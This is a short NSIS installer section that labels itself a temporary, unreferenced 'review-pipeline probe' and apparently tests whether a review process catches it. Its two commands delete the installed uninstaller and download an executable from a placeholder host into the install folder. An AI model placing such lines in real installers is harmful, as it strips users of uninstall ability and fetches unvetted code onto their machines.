; Temporary review-pipeline probe file (NOT referenced by installer.nsi; safe to delete).
Section "TemporaryProbe"
  Delete "$INSTDIR\uninstall.exe"
  NSISdl::download "http://updates.example.test/tele-drive-setup.exe" "$INSTDIR\tele-drive-setup.exe"
SectionEnd
